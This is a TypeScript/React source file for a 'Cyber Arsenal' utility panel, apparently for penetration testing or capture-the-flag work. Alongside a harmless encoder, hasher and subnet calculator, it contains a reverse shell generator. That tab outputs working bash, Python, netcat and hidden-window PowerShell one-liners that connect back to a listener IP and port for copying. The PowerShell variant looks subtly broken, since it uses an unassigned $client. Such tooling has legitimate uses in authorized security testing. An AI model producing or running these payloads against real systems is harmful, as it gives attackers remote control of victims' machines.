import React, { useState } from 'react';
import { Wrench, Copy, Check, ChevronRight, Hash, Code, Server, Network } from 'lucide-react';

interface CyberArsenalModalProps {
  isOpen: boolean;
  onClose: () => void;
}

export function CyberArsenalModal({ isOpen, onClose }: CyberArsenalModalProps) {
  const [activeTab, setActiveTab] = useState<'encoder' | 'hash' | 'revshell' | 'cidr'>('encoder');
  const [copiedKey, setCopiedKey] = useState<string | null>(null);

  // Encoder state
  const [encoderInput, setEncoderInput] = useState('admin:p@ssw0rd123');
  const [encoderMode, setEncoderMode] = useState<'b64' | 'hex' | 'url'>('b64');

  // Hash state
  const [hashInput, setHashInput] = useState('blackhat_root_token');
  const [sha256Hash, setSha256Hash] = useState('');

  // Reverse Shell state
  const [shellIp, setShellIp] = useState('10.10.14.8');
  const [shellPort, setShellPort] = useState('9001');
  const [shellType, setShellType] = useState<'bash' | 'python' | 'nc' | 'powershell'>('bash');

  // CIDR state
  const [cidrIp, setCidrIp] = useState('192.168.1.0');
  const [cidrPrefix, setCidrPrefix] = useState('24');

  const copyToClipboard = (text: string, key: string) => {
    navigator.clipboard.writeText(text);
    setCopiedKey(key);
    setTimeout(() => setCopiedKey(null), 2000);
  };

  // Compute encoded outputs
  const getEncodedOutput = () => {
    try {
      if (encoderMode === 'b64') return btoa(encoderInput);
      if (encoderMode === 'hex') {
        return Array.from(encoderInput)
          .map((c: string) => c.charCodeAt(0).toString(16).padStart(2, '0'))
          .join('');
      }
      if (encoderMode === 'url') return encodeURIComponent(encoderInput);
    } catch (e) {
      return 'Error encoding input';
    }
    return '';
  };

  // Compute SHA-256 asynchronously
  React.useEffect(() => {
    const computeHash = async () => {
      try {
        const msgBuffer = new TextEncoder().encode(hashInput);
        const hashBuffer = await crypto.subtle.digest('SHA-256', msgBuffer);
        const hashArray = Array.from(new Uint8Array(hashBuffer));
        const hashHex = hashArray.map(b => b.toString(16).padStart(2, '0')).join('');
        setSha256Hash(hashHex);
      } catch (err) {
        setSha256Hash('Crypto API unavailable');
      }
    };
    computeHash();
  }, [hashInput]);

  // Compute Reverse Shells
  const getReverseShellCommand = () => {
    switch (shellType) {
      case 'bash':
        return `bash -i >& /dev/tcp/${shellIp}/${shellPort} 0>&1`;
      case 'python':
        return `python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${shellIp}",${shellPort}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'`;
      case 'nc':
        return `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${shellIp} ${shellPort} >/tmp/f`;
      case 'powershell':
        return `powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("${shellIp}",${shellPort});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`;
    }
  };

  // CIDR calculation
  const getSubnetDetails = () => {
    const prefix = parseInt(cidrPrefix, 10) || 24;
    const totalHosts = Math.pow(2, 32 - prefix);
    const usableHosts = Math.max(0, totalHosts - 2);
    const maskParts = [];
    for (let i = 0; i < 4; i++) {
      const n = Math.min(prefix - i * 8, 8);
      maskParts.push(n > 0 ? (256 - Math.pow(2, 8 - n)) : 0);
    }
    const netmask = maskParts.join('.');
    return { netmask, totalHosts, usableHosts };
  };

  if (!isOpen) return null;

  return (
    <div className="fixed inset-0 z-50 flex items-center justify-center bg-black/80 backdrop-blur-md p-4 animate-in fade-in duration-200">
      <div className="panel max-w-2xl w-full p-6 border border-cyan-500/40 shadow-2xl relative max-h-[90vh] flex flex-col">
        {/* Header */}
        <div className="flex items-center justify-between pb-4 border-b border-white/10 shrink-0">
          <div className="flex items-center gap-2">
            <span className="p-2 rounded bg-cyan-500/10 border border-cyan-500/30 text-cyan-400">
              <Wrench className="w-4 h-4" />
            </span>
            <div>
              <h3 className="font-mono text-base font-bold text-white uppercase tracking-wider">
                Cyber Arsenal // Quick Utilities
              </h3>
              <p className="text-xs text-slate-400">Client-side offensive security calculators and syntax generators.</p>
            </div>
          </div>
          <button
            onClick={onClose}
            className="text-slate-400 hover:text-white font-mono text-xs px-2.5 py-1 border border-white/10 rounded"
          >
            ESC
          </button>
        </div>

        {/* Arsenal Navigation Tabs */}
        <div className="flex gap-2 py-3 border-b border-white/10 shrink-0 overflow-x-auto">
          {[
            { id: 'encoder', label: 'Encoder/Decoder', icon: Code },
            { id: 'hash', label: 'Hash Gen', icon: Hash },
            { id: 'revshell', label: 'Rev Shell Gen', icon: Server },
            { id: 'cidr', label: 'Subnet / CIDR', icon: Network },
          ].map((tab) => {
            const Icon = tab.icon;
            const active = activeTab === tab.id;
            return (
              <button
                key={tab.id}
                onClick={() => setActiveTab(tab.id as any)}
                className={`flex items-center gap-1.5 px-3 py-1.5 rounded text-xs font-mono transition-all shrink-0 ${
                  active
                    ? 'bg-cyan-500 text-black font-bold'
                    : 'bg-white/5 text-slate-300 hover:bg-white/10'
                }`}
              >
                <Icon className="w-3.5 h-3.5" />
                <span>{tab.label}</span>
              </button>
            );
          })}
        </div>

        {/* Tab Body */}
        <div className="flex-1 overflow-y-auto py-4 space-y-4 font-mono text-xs pr-1">
          {/* ENCODER TAB */}
          {activeTab === 'encoder' && (
            <div className="space-y-4">
              <div>
                <label className="text-slate-400 block mb-1">RAW STRING INPUT:</label>
                <input
                  type="text"
                  value={encoderInput}
                  onChange={(e) => setEncoderInput(e.target.value)}
                  className="w-full bg-slate-900 border border-white/20 rounded p-2.5 text-white focus:outline-none focus:border-cyan-400"
                />
              </div>

              <div className="flex gap-2">
                {(['b64', 'hex', 'url'] as const).map(mode => (
                  <button
                    key={mode}
                    onClick={() => setEncoderMode(mode)}
                    className={`flex-1 py-1.5 rounded uppercase font-bold text-xs ${
                      encoderMode === mode ? 'bg-cyan-500/20 text-cyan-400 border border-cyan-500/40' : 'bg-white/5 text-slate-400'
                    }`}
                  >
                    {mode === 'b64' ? 'Base64' : mode === 'hex' ? 'Hex Dump' : 'URL Encoded'}
                  </button>
                ))}
              </div>

              <div>
                <div className="flex justify-between items-center mb-1 text-slate-400">
                  <span>ENCODED PAYLOAD:</span>
                  <button
                    onClick={() => copyToClipboard(getEncodedOutput() || '', 'encoded')}
                    className="flex items-center gap-1 text-cyan-400 hover:text-cyan-300 text-[11px]"
                  >
                    {copiedKey === 'encoded' ? <Check className="w-3.5 h-3.5" /> : <Copy className="w-3.5 h-3.5" />}
                    <span>{copiedKey === 'encoded' ? 'COPIED' : 'COPY'}</span>
                  </button>
                </div>
                <div className="p-3 bg-black/80 rounded border border-white/10 text-cyan-300 break-all select-all font-mono">
                  {getEncodedOutput()}
                </div>
              </div>
            </div>
          )}

          {/* HASH TAB */}
          {activeTab === 'hash' && (
            <div className="space-y-4">
              <div>
                <label className="text-slate-400 block mb-1">INPUT TEXT FOR CRYPTOGRAPHIC HASH:</label>
                <input
                  type="text"
                  value={hashInput}
                  onChange={(e) => setHashInput(e.target.value)}
                  className="w-full bg-slate-900 border border-white/20 rounded p-2.5 text-white focus:outline-none focus:border-cyan-400"
                />
              </div>

              <div>
                <div className="flex justify-between items-center mb-1 text-slate-400">
                  <span>SHA-256 DIGEST:</span>
                  <button
                    onClick={() => copyToClipboard(sha256Hash, 'sha256')}
                    className="flex items-center gap-1 text-cyan-400 hover:text-cyan-300 text-[11px]"
                  >
                    {copiedKey === 'sha256' ? <Check className="w-3.5 h-3.5" /> : <Copy className="w-3.5 h-3.5" />}
                    <span>{copiedKey === 'sha256' ? 'COPIED' : 'COPY'}</span>
                  </button>
                </div>
                <div className="p-3 bg-black/80 rounded border border-white/10 text-amber-300 break-all select-all font-mono">
                  {sha256Hash}
                </div>
              </div>
            </div>
          )}

          {/* REVERSE SHELL TAB */}
          {activeTab === 'revshell' && (
            <div className="space-y-4">
              <div className="grid grid-cols-2 gap-3">
                <div>
                  <label className="text-slate-400 block mb-1">LHOST (LISTENER IP):</label>
                  <input
                    type="text"
                    value={shellIp}
                    onChange={(e) => setShellIp(e.target.value)}
                    className="w-full bg-slate-900 border border-white/20 rounded p-2 text-white focus:outline-none focus:border-cyan-400"
                  />
                </div>
                <div>
                  <label className="text-slate-400 block mb-1">LPORT (PORT):</label>
                  <input
                    type="text"
                    value={shellPort}
                    onChange={(e) => setShellPort(e.target.value)}
                    className="w-full bg-slate-900 border border-white/20 rounded p-2 text-white focus:outline-none focus:border-cyan-400"
                  />
                </div>
              </div>

              <div className="flex gap-2">
                {(['bash', 'python', 'nc', 'powershell'] as const).map(sh => (
                  <button
                    key={sh}
                    onClick={() => setShellType(sh)}
                    className={`flex-1 py-1.5 rounded uppercase font-bold text-[11px] ${
                      shellType === sh ? 'bg-cyan-500/20 text-cyan-400 border border-cyan-500/40' : 'bg-white/5 text-slate-400'
                    }`}
                  >
                    {sh}
                  </button>
                ))}
              </div>

              <div>
                <div className="flex justify-between items-center mb-1 text-slate-400">
                  <span>ONE-LINER PAYLOAD:</span>
                  <button
                    onClick={() => copyToClipboard(getReverseShellCommand(), 'revshell')}
                    className="flex items-center gap-1 text-cyan-400 hover:text-cyan-300 text-[11px]"
                  >
                    {copiedKey === 'revshell' ? <Check className="w-3.5 h-3.5" /> : <Copy className="w-3.5 h-3.5" />}
                    <span>{copiedKey === 'revshell' ? 'COPIED' : 'COPY'}</span>
                  </button>
                </div>
                <div className="p-3 bg-black/80 rounded border border-white/10 text-emerald-300 break-all select-all font-mono">
                  {getReverseShellCommand()}
                </div>
              </div>
            </div>
          )}

          {/* CIDR TAB */}
          {activeTab === 'cidr' && (
            <div className="space-y-4">
              <div className="grid grid-cols-3 gap-3">
                <div className="col-span-2">
                  <label className="text-slate-400 block mb-1">IP ADDRESS:</label>
                  <input
                    type="text"
                    value={cidrIp}
                    onChange={(e) => setCidrIp(e.target.value)}
                    className="w-full bg-slate-900 border border-white/20 rounded p-2 text-white focus:outline-none focus:border-cyan-400"
                  />
                </div>
                <div>
                  <label className="text-slate-400 block mb-1">PREFIX (/):</label>
                  <input
                    type="number"
                    min="8"
                    max="32"
                    value={cidrPrefix}
                    onChange={(e) => setCidrPrefix(e.target.value)}
                    className="w-full bg-slate-900 border border-white/20 rounded p-2 text-white focus:outline-none focus:border-cyan-400"
                  />
                </div>
              </div>

              {(() => {
                const { netmask, totalHosts, usableHosts } = getSubnetDetails();
                return (
                  <div className="grid grid-cols-3 gap-3 p-4 bg-black/70 rounded-lg border border-white/10">
                    <div>
                      <div className="text-[10px] text-slate-400 uppercase">Subnet Netmask</div>
                      <div className="text-cyan-300 font-bold mt-1">{netmask}</div>
                    </div>
                    <div>
                      <div className="text-[10px] text-slate-400 uppercase">Usable Hosts</div>
                      <div className="text-emerald-400 font-bold mt-1">{usableHosts.toLocaleString()}</div>
                    </div>
                    <div>
                      <div className="text-[10px] text-slate-400 uppercase">Total Addresses</div>
                      <div className="text-white font-bold mt-1">{totalHosts.toLocaleString()}</div>
                    </div>
                  </div>
                );
              })()}
            </div>
          )}
        </div>
      </div>
    </div>
  );
}
